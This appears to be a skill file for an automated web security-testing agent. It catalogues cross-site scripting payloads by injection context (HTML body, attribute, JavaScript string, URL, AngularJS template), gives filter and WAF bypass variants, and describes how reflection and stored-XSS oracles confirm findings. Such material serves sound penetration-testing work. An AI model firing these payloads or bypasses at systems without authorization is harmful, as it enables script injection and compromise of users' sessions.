---
name: xss-payloads
description: Concrete XSS payloads by injection context (HTML body, attribute, JS string, URL, template), with encodings, plus how reflection and stored_xss oracles confirm them
---

# Cross-Site Scripting — Payload Arsenal

The payload MUST match the context the input lands in; a `<script>` tag inside a JS string or an HTML
attribute does nothing. Confirm reflection with the `reflection` oracle (the exact marker comes back
un-encoded in a place it would execute) and persistence with `stored_xss` (the marker survives a write and
reappears on a second, independent read). Use a unique marker like `secaiXSS7h3re` so the oracle can tell
your injection from noise.

## Key Vulnerabilities

### HTML body context
- `<script>alert(1)</script>` ; `<img src=x onerror=alert(1)>` ; `<svg onload=alert(1)>`
- Tag-eating filters: `<svg/onload=alert(1)>` , `<img src=x onerror=alert`+`(1)>` , `<body onpageshow=alert(1)>`

### HTML attribute context (input inside `value="..."`)
- Break out: `"><svg onload=alert(1)>` ; `"><img src=x onerror=alert(1)>`
- Unquoted attribute: ` onmouseover=alert(1) x=` ; event handler without breaking the tag
- Can't break quotes? `" autofocus onfocus=alert(1) "` stays inside the attribute set

### JavaScript string context (input inside `var x = '...'`)
- `'-alert(1)-'` ; `';alert(1);//` ; `\'-alert(1)//` (when a backslash is added by a naive escaper)
- Template literal: `${alert(1)}` when reflected inside backticks

### URL / href / src context
- `javascript:alert(1)` in an `href`/`src` the app echoes; `data:text/html,<script>alert(1)</script>`

### Known-markup / DOM sinks
- `#` fragment reflected into `innerHTML`/`document.write`; AngularJS `{{constructor.constructor('alert(1)')()}}`
  (see the ssti payloads for client-side template engines)

## Testing Methodology

1. Inject a unique harmless marker first (`secaiXSS7h3re`) and read where it lands — HTML text, attribute,
   JS, URL — BEFORE choosing a breakout. The context decides the payload.
2. Send the context-matched breakout and confirm with `run_oracle` → `reflection`: it passes only when the
   marker returns in an executable position and is NOT HTML-entity-encoded; a reflected-but-encoded marker
   is correctly NOT a finding.
3. For a value that is saved (profile field, comment), write it, then on a SECOND request read the page as
   another identity and confirm with `stored_xss`: persistence + un-encoded reappearance is the proof.
4. Filtered? Re-phrase with waf-bypass (case `<ScRiPt>`, split event handlers, HTML entities a sink decodes,
   `%00`/newline insertion) — same payload, different clothing; do not switch to an unrelated gadget.

## Validation

The `reflection` oracle confirms when the unique marker returns in an EXECUTABLE position un-encoded; `stored_xss` confirms when it survives a write and reappears on an independent read. A marker visible in the raw HTML is not enough if it is HTML-entity-encoded.

## False Positives

- A reflected-but-ENCODED marker (`&lt;script&gt;`) is correctly NOT a finding — the app neutralised it.
- A marker inside an HTML comment, a non-executed `<textarea>`/`<title>`, or a JSON `Content-Type` response does not execute; context decides, not mere presence.
- Self-XSS reachable only by pasting into your own devtools is not a vulnerability.
